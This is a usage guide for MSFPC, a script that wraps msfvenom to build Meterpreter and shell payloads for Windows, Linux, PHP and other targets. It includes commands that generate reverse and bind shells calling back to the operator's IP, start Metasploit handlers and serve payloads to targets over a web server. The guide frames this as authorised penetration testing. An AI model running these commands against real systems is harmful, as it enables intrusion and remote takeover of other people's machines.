# Introduction

+ MSFvenom Payload Creator (MSFPC) is a small script that makes basic Meterpreter and shell payloads with `msfvenom`.
+ `msfvenom` has many options. MSFPC asks a few questions and builds a correct command for you.
+ It writes the payload file and a Metasploit handler `.rc` file. It also shows the checksum and file type.
+ It can start a quick web server to serve the payload to the target.
+ MSFPC is a helper for the Metasploit Framework. The framework does the real work. See `metasploit.md` in this folder.
+ Use it only on systems that you own, or that you have written permission to test.

# How it works

```
 msfpc <TYPE> <LHOST> <PORT> <CMD|MSF> <BIND|REVERSE> <STAGED|STAGELESS> <TCP|HTTP|HTTPS|FIND_PORT>
   |
   +--> builds a msfvenom command
   +--> writes the payload file
   +--> writes a handler .rc file
   +--> prints: msfconsole -q -r <handler.rc>
```

+ The first argument selects the payload type (for example Windows `.exe`, Linux `.elf`, or PHP).
+ The second argument is your IP address or an interface name. If you give an interface, MSFPC uses its IP address.
+ If you leave out a value, MSFPC uses the default, or it asks in a menu. The default port is 443, the default direction is reverse, and the default stage type is staged.
+ `MSF` means Meterpreter. `CMD` means a normal command shell.

# Commands

1. **Install on Kali:**
```bash
$ sudo apt install msfpc
```

2. **Show the help:**
```bash
$ msfpc -h
$ msfpc help verbose
```

3. **Make an interactive Windows Meterpreter bind payload on port 5555:**
```bash
$ msfpc windows bind 5555 verbose
```
+ MSFPC asks for the interface. It writes the `.exe` file and the handler `.rc` file in the current directory.

4. **Make a Windows reverse Meterpreter payload with the IP of eth0:**
```bash
$ msfpc windows eth0
```
+ The default port is 443. The default type is `windows/meterpreter/reverse_tcp`.

5. **Make a Linux ELF reverse shell on port 4444:**
```bash
$ msfpc elf bind eth0 4444
```

6. **Make a Python stageless command shell over HTTPS:**
```bash
$ msfpc stageless cmd py https
```

7. **Make one payload for every type, with the IP of eth1:**
```bash
$ msfpc verbose loop eth1
```

8. **Make all Meterpreter combinations with the WAN IP:**
```bash
$ msfpc msf batch wan
```

9. **Start the handler that MSFPC created:**
```bash
$ msfconsole -q -r /root/windows-meterpreter-staged-reverse-tcp-443-exe.rc
```

10. **Serve the payload from a quick web server:**
```bash
$ python3 -m http.server 8080
```
+ MSFPC prints a similar command in older output with `python2 -m SimpleHTTPServer`. Use the `python3` form on current systems.

## Arguments

```text
msfpc <TYPE> (<DOMAIN/IP>) (<PORT>) (<CMD/MSF>) (<BIND/REVERSE>) (<STAGED/STAGELESS>) (<TCP/HTTP/HTTPS/FIND_PORT>) (<BATCH/LOOP>) (<VERBOSE>)
```

+ `<TYPE>` — `APK`, `ASP`, `ASPX`, `Bash`, `Java`, `Linux`, `OSX`, `Perl`, `PHP`, `Powershell`, `Python`, `Tomcat`, or `Windows`.
+ `<DOMAIN/IP>` — your IP or hostname, or an interface name such as `eth0` or `wan`.
+ `<PORT>` — the listen port. The default is 443.
+ `<CMD/MSF>` — a normal shell (`cmd`) or Meterpreter (`msf`). The default is `msf` where it is supported.
+ `<BIND/REVERSE>` — `bind` opens a port on the target. `reverse` makes the target connect back to you. The default is `reverse`.
+ `<STAGED/STAGELESS>` — `staged` sends a small first part and downloads the rest. `stageless` is one complete file. The default is `staged`.
+ `<TCP/HTTP/HTTPS/FIND_PORT>` — the transport. The default is `tcp`. `find_port` tries many ports to get past a firewall.
+ `<BATCH/LOOP>` — `batch` makes all combinations. `loop` makes one for each type.
+ `<VERBOSE>` — print more information.

## Notes

+ Kali: `sudo apt install msfpc`. It depends on `metasploit-framework`. The default metapackage includes it.
+ Arch: install Metasploit from the AUR, then get `msfpc` from the upstream repository or the BlackArch repository.
+ MSFPC calls `msfvenom`. If `msfvenom` is not in your `PATH`, MSFPC fails.
+ A staged payload is small, but it needs a handler. The target must be able to reach your listener. A stageless payload is bigger and does not need a second download.
+ Default `msfvenom` payloads are well known to antivirus. Do not use them as an antivirus test. For an evasion test, use a dedicated tool and a lab.
+ The handler `.rc` file contains your `LHOST` and `LPORT`. Check them before you start the handler.
+ The reverse payload needs your listener to be reachable. Check the firewall on your host. On a cloud host, open the security group for the port.
+ Remove payload files from the target and clean up the handler files when the test ends.
